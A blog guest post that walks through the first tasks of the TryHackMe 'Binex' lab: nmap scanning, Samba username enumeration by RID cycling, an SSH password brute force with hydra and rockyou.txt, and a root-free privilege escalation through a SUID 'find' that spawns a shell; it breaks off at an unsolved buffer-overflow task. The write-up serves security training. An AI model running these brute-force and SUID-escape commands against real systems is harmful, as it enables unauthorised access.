---
date: 2023-12-22
modified: 2023-12-22
description: This is a guest post by HiSch with notes from a challenge we did @tryhackme called Binex.
tags:
- Tech
- Security
---

# Binex

This is a guest post by HiSch with notes from a challenge we did @[tryhackme](https://tryhackme.com) called [Binex](https://tryhackme.com/room/Binex).

## 0. Preparation

Add the current target IP to `/etc/hosts`, so you don't have to remember it. Replace `<ROOM_IP>` with the address assigned by the room:

```sh
sudoedit /etc/hosts
```

``` text
<ROOM_IP> binex.thm
```

## 1. Task 1: Gain initial access

The first step, as usual, is enumerating the machine:

```sh
nmap -A binex.thm
```

``` text
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 3f:36:de:da:2f:c3:b7:78:6f:a9:25:d6:41:dd:54:69 (RSA)
|   256 d0:78:23:ee:f3:71:58:ae:e9:57:14:17:bb:e3:6a:ae (ECDSA)
|_  256 4c:de:f1:49:df:21:4f:32:ca:e6:8e:bc:6a:96:53:e5 (EdDSA)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)
```

SMB/Samba is exposed on ports `139` and `445`. The room hint says that the RID range `1000-1003` is of special interest and that the longest username has a weak password.

Legacy `enum4linux` has a RID-cycling option for that range:

```sh
enum4linux -R 1000-1003 binex.thm
```

``` text
(..)
S-1-22-1-1002 Unix User\********* (Local User)
(..)
```

Use the discovered username with the room's password list. The example assumes Kali's `rockyou.txt` is available and uncompressed. A bare `<username>` would be interpreted as shell redirection, so put the actual name in a quoted variable:

```sh
LAB_USER='USERNAME_FROM_ENUMERATION'
hydra -l "$LAB_USER" -P /usr/share/wordlists/rockyou.txt ssh://binex.thm
```

``` text
(..)
[22][ssh] host: binex.thm   login: <username>   password: <password>
(..)
```

Log in through SSH, entering the recovered password at the prompt:

```sh
ssh "$LAB_USER"@binex.thm
```

## 2. Task 2: SUID :: Binary 1

The task asks us to use a SUID executable to gain access as `des`. Search for regular files with the SUID bit set:

```sh
find / -type f -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```

``` text
(..)
-rwsr-sr-x 1 des des 238080 Nov  5  2017 /usr/bin/find
(..)
```

`/usr/bin/find` is owned by `des`, not root, and has both SUID and SGID bits set. [GTFOBins](https://gtfobins.github.io/gtfobins/find/) shows how its `-exec` action can start a shell. On this room's system, `/bin/sh -p` preserves the acquired effective user ID:

```sh
/usr/bin/find . -exec /bin/sh -p \; -quit
```

``` console
$ whoami
des
$ cat /home/des/flag.txt
Good job on exploiting the SUID file. Never assign +s to any system executable files. Remember, Check gtfobins.

You flag is THM{<FLAG>}

login crdential (In case you need it)
username: des
password: <password>

```

## 3. Task 3: Buffer Overflow :: Binary 2

This is where it gets interesting. The SUID executable `/home/des/bof` asks for a string and echoes it to standard output. Conveniently, its source is beside it at `/home/des/bof64.c`.

Use these absolute paths: the SUID shell changes the effective user ID but does not necessarily change `$HOME` or the current directory. `~./bof` is not a valid spelling of a home-directory path.

## ...to be continued

This write-up stops at discovering the second binary and its source. It does not yet provide a buffer-overflow analysis or a completed solution to that task.
